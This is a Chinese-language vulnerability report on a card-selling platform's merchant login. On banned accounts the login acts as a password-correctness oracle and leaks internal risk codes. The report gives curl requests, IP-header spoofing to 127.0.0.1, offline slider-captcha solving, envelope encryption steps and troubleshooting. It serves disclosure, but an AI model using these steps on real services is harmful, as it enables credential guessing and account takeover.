# 商家端登录对已封禁账号仍完整执行口令比对 → 零鉴权口令正确性 oracle + 内部风控代号外泄

## 0. 适用面
16688 系（秋风发卡同族）商家端 SPA，登录链：
`/merchantApi/Common/captchaStart` → `/merchantApi/Common/captchaCheck`（换 ticket）
→ `/merchantApi/Auth/cryptoConfig`（取信封公钥）→ `/merchantApi/Auth/login`（信封提交）。
零账号、零 Cookie 可达前四步。

**核心缺陷**：对一个**已被永久封禁**的商户账号，服务端仍然完整执行口令校验：
- 口令正确 → 进风控分支，回 140B 且**原文吐出内部风控代号 EBlack 与解冻时间**；
- 口令错误 → 回 73B「邮箱或密码不正确」。
两态可区分 ⇒ 任何掌握商户邮箱的人都能在**未认证状态下判定该口令是否正确**，
且 140B 文案顺手泄漏"该账号被永久封禁"这一运营事实。

## 1. 前置（缺一不可）
- 零账号零 Cookie；直连真实边缘 `--resolve <host>:443:<edge_ip>` 或裸 TLS 不设 ALPN
  （`curl` 在部分出口对该域恒 TLS eof，用 Python ssl 裸 socket 最稳）。
- 五个 IP 头全部置 127.0.0.1：`X-Real-IP` / `CF-Connecting-IP` / `True-Client-IP` / `X-Forwarded-For` / `Client-IP`。
- `captchaStart` 与 `captchaCheck` **必须在同一条 TLS keep-alive 连接上**（ticket 单次且连接绑定）。
- Python3 + numpy/Pillow（离线解滑块）+ pycryptodome（RSA-OAEP-SHA1 / AES-256-GCM）。
- 一个已知注册过的商户邮箱（否则走到"邮箱不存在"分支，判据失效）。
- 串行 ≥3.4s，别并发（会触发边缘 520）。

## 2. 四步复现
```bash
# ① 人机素材：零鉴权全量下发（含完整 background/piece base64）
curl -sk --noproxy '*' --resolve <HOST>:443:<EDGE_IP> -X POST \
  "https://<HOST>/merchantApi/Common/captchaStart" -H 'Content-Type: application/json' -d '{}'
#  → {"code":1,"data":{"challengeId":"...","boardWidth":300,"boardHeight":150,
#      "pieceSize":52,"pieceTop":89,"background":"data:image/png;base64,...","piece":"data:image/png;base64,..."}}

# ② 离线求缺口 x（0 发包）：灰度 |gx|+|gy| 梯度 + alpha>60 掩膜做归一化互相关，
#    另一路梯度幅值 top-30% 做 Jaccard，两法取同一极值点 → slideX（本例 181）

# ③ 同连接换 ticket
curl ... -X POST "https://<HOST>/merchantApi/Common/captchaCheck" -H 'Content-Type: application/json' \
  -d '{"challengeId":"<id>","slideX":181,"track":[{"t":<epoch_ms>,"x":0},...,{"t":<epoch_ms>,"x":181}]}'
#  → {"code":1,"msg":"success","time":...,"data":{"ticket":"<32 字符>"}}

# ④ 取信封公钥
curl ... -X POST "https://<HOST>/merchantApi/Auth/cryptoConfig" -H 'Content-Type: application/json' -d '{}'
#  → {"code":1,"data":{"enabled":1,"kid":"<版本号>","alg":"RSA-OAEP-256+AES-256-GCM",
#      "ts_ttl":300,"public_key":"-----BEGIN PUBLIC KEY-----..."}}

# ⑤ 信封提交（明文只有 email/password/ticket）
#   ek  = b64( RSA-OAEP-SHA1( 32B AES key ) )
#   iv  = b64( 12B ) ; tag = b64( 16B ) ; ciphertext = b64( AES-256-GCM(明文) )
#   ts  = 当前秒 ; nonce = 32 hex ; aad = "<kid>.<ts>.<nonce>"
```
返回判读：
```
正确口令 → 200 / 140B
{"code":0,"msg":"商户已封禁，风控内容：商户已封禁EBlack，解冻时间：2099-12-31 23:59:59","time":...,"data":null}
错误口令 → 200 / 73B
{"code":0,"msg":"邮箱或密码不正确","time":...,"data":null}
```

## 3. 判据与定位
| 观测 | 含义 |
|---|---|
| 73B「邮箱或密码不正确」 | 口令错，或邮箱未注册（两者同形，需一个已知注册邮箱做锚点） |
| 140B 含 `EBlack` + 解冻时间 | 口令**正确**，账号真实存在且被判永久封禁 |
| 两发仅差 password 字段、其余（kid/nonce/ticket 轮换后）一致 | 差分成立，oracle 成立 |

**阴性对照**：只改 password，其余参数结构不变、换新 ticket，响应从 140B 变 73B 且不出现 EBlack ⇒
说明 140B 是"口令命中后的风控分支"，不是某种通用错误页。

## 4. 放大面与边界
- 放大：自研滑块可 100% 程序化通过（素材零鉴权下发、离线求解、同连接换票），
  因此口令探测对未认证方**没有人工门槛**；掌握任一商户邮箱即可无人工介入地判定口令是否被命中。
- 边界（如实）：本轮只做了 1 错 1 对两发，**未测** merchant 侧频控/锁定阈值，
  不得写成"可无限量做凭据强度验证"。adminApi 侧历史已知 4 次失败锁 10 分钟。
- 附带泄露：`EBlack` 是内部风控代号原文、`2099-12-31` 说明"永久封禁由后台单点控制"。

## 5. 失败常见原因
1. 用了 curl 且该域 TLS eof → 改 Python ssl 裸 socket，不设 ALPN。
2. `captchaStart` 与 `captchaCheck` 分了两条连接 → ticket 绑定连接，必然失败。
3. `track` 时间戳不是真实 epoch 毫秒，或点数太少/线性匀速 → 被行为判据拒。
4. `aad` 拼错（必须是 `kid.ts.nonce` 三段点分）或 `ts` 超出 `ts_ttl`（300s）→ 信封解不开，报错形态与口令错不同。
5. 用未注册邮箱 → 恒回 73B，误判成"oracle 不成立"。
6. 滑块求解取中值/平均值而不是梯度相关极值点 → slideX 偏几像素即失败。